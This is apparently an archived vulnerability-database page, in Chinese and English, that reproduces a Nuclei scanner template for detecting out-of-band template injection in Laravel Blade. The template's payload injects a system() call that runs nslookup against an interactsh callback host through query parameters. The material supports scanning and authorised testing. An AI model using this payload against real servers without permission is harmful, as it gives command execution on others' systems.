---
title: 'blade-oob: Laravel Blade 11.27.2 - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: laravel
product: Laravel Blade
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/blade-oob.yaml
biupoc_url: https://poc.biu.life/ti/OoT1DDdYxsAgjpZ6CQTn9r17-pQmAaoWCb55b62GAAstg2qpYwtyOiqXMZd_AyteQ4ZbNjdupaHhlR9-MoyYmM99RHtsVlIGStM04I2VriANNa46UK8Q
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/laravel-blade-out-of-band-template-injection-ssti-scanner
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://laravel.com/docs/11.x/blade
---

# blade-oob: Laravel Blade 11.27.2 - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OoT1DDdYxsAgjpZ6CQTn9r17-pQmAaoWCb55b62GAAstg2qpYwtyOiqXMZd_AyteQ4ZbNjdupaHhlR9-MoyYmM99RHtsVlIGStM04I2VriANNa46UK8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Laravel Blade
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: blade-oob

info:
  name: Laravel Blade 11.27.2 - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://laravel.com/docs/11.x/blade
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%7B%7Bsystem%28%27nslookup%20-type=SRV%20{{interactsh-url}}%27%29%7D%7D%0A'

    skip-variables-check: true

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a0047304502200fbe63bd2f1255654c93ddedae62499fdfcb8ac4496041cc3da3caca97b1bc00022100bcce8a6791c82c2c40fbf9f614484ca12b3bd7c002f373534fd3085a6d5de7d2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_blade-oob-laravel-blade-11-27-2-out-of-band-template-injection.yaml`](../../pocs/2025/2025_blade-oob-laravel-blade-11-27-2-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/blade-oob.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/laravel-blade-out-of-band-template-injection-ssti-scanner
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/projectdiscovery/nuclei-templates
- https://laravel.com/docs/11.x/blade
